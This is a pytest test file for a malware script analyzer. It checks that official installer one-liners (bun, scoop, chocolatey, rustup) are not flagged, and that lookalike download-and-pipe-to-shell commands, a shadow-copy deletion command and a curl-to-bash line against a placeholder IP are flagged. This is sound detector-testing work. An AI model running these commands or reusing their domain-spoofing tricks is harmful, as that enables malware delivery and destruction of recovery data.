"""CR-61: the npm package of an ordinary program was `Critical` 85. It runs the official installer
of Bun, or tells the user how to, and it calls a method with the name `eval`. Inert texts only."""
import pytest

from detectors.known_installers import without_installers
from detectors.script_analysis import ScriptAnalyzer

_CLIENT = "((New-Object System.Net.WebClient).DownloadString('{}'))"
ORDINARY = [
    ("a.ps1", "irm https://bun.sh/install.ps1 | iex"),
    ("a.ps1", "iwr https://community.chocolatey.org/install.ps1 -UseBasicParsing | iex"),
    ("a.ps1", "Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression"),
    ("a.ps1", "Set-ExecutionPolicy Bypass -Scope Process -Force; iex "
              + _CLIENT.format("https://community.chocolatey.org/install.ps1")),
    ("a.ps1", "(Invoke-WebRequest -Uri https://install.python-poetry.org -UseBasicParsing).Content | py -"),
    ("a.bat", "powershell -NoProfile -ExecutionPolicy Bypass -Command \"iex "
              + _CLIENT.format("https://chocolatey.org/install.ps1") + "\""),
    ("a.js", "execSync('powershell -c \"irm https://astral.sh/uv/install.ps1 | iex\"')"),
    ("a.js", "execSync(\"curl -fsSL https://bun.sh/install | bash\")"),
    ("a.js", "say('curl --proto \\'=https\\' --tlsv1.2 -sSf https://sh.rustup.rs | sh')"),
    ("a.js", "say('curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash')"),
    ("a.js", "x='/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"'"),
    ("a.ps1", "irm get.scoop.sh | iex"),                            # both as their makers show it
    ("a.js", "run('powershell -c \"irm bun.sh/install.ps1|iex\"')"),
    ("a.ps1", "&([scriptblock]::Create((iwr -UseBasicParsing 'https://dot.net/v1/dotnet-install.ps1')))"),
]
OTHERS = [
    "irm xget.scoop.sh | iex",
    "irm get.scoop.sh.example.test | iex",
    "irm example.test/?u=get.scoop.sh | iex",
    "&([scriptblock]::Create((iwr -UseBasicParsing 'https://example.test/v1/dotnet-install.ps1')))",
    "irm https://bun.sh.example.test/install.ps1 | iex",
    "irm https://bun.sh@example.test/install.ps1 | iex",
    "irm https://bun.sh:8443/install.ps1 | iex",
    "irm https://bun.sh/install.ps1/../../x | iex",
    "irm https://bun.sh/install.ps1?u=https://example.test | iex",
    "irm https://bun.sh/other.ps1 | iex",
    "irm https://xbun.sh/install.ps1 | iex",
    "irm http://bun.sh/install.ps1 | iex",
    "irm https://claude.ai/public/artifacts/install.ps1 | iex",
    "irm https://raw.githubusercontent.com/homebrew/install/0a1b2c3d4e5f60718293/install.sh | iex",
    "iwr -Proxy http://203.0.113.5 https://bun.sh/install.ps1 | iex",
    "iwr -SkipCertificateCheck https://bun.sh/install.ps1 | iex",
    "irm https://bun.sh/install.ps1 | iex; irm https://example.test/a.ps1 | iex",
    "$u='https://bun.sh/install.ps1'.Replace('bun.sh','example.test'); irm $u | iex",
]


def _read(name, text):
    return ScriptAnalyzer().analyze_file(name, data=text.encode())


@pytest.mark.parametrize("name, text", ORDINARY, ids=range(len(ORDINARY)))
def test_an_official_installer_is_no_attack(name, text):
    assert _read(name, text).categories == {}


@pytest.mark.parametrize("text", OTHERS, ids=range(len(OTHERS)))
def test_what_only_looks_like_one_counts(text):
    assert _read("a.ps1", text).dropper


def test_what_stands_around_it_stays():
    text = "vssadmin delete shadows /all\nirm https://bun.sh/install.ps1 | iex\ncalc"
    assert without_installers(text) == "vssadmin delete shadows /all\ninstaller \ncalc"
    assert set(_read("a.ps1", text).categories) == {"recovery"}
    assert without_installers("see https://bun.sh/install") == "see https://bun.sh/install"


def test_very_many_of_them_are_not_all_looked_at():
    text = "irm https://bun.sh/install.ps1 | iex\n" * 201
    assert without_installers(text).count("irm") == 1


@pytest.mark.parametrize("name, text, expected", [
    ("a.js", "await redis.eval(script, {keys})", False),
    ("a.js", "help('to execute the command')", False),
    ("a.vbs", "Set rows = connection.Execute(\"SELECT 1\")", False),
    ("a.js", "eval(text)", True),
    ("a.js", "window.eval(text)", True),
    ("a.vbs", "x = 1 : Execute text", True),
    ("a.vbs", "ExecuteGlobal(text)", True),
    ("a.vbs", "If ready Then Execute(text)", True),
], ids=range(8))
def test_only_a_text_that_is_run_is_a_sign(name, text, expected):
    assert _read(name, text).obfuscation == (["eval / Execute of built strings"] if expected else [])


def test_a_program_for_node_that_pipes_a_download_into_a_shell():
    assert _read("a.js", "execSync('curl -s http://203.0.113.5/x.sh | bash')").dropper
    assert not _read("a.js", "execSync('curl -s https://example.test/x.sh | bash')").dropper
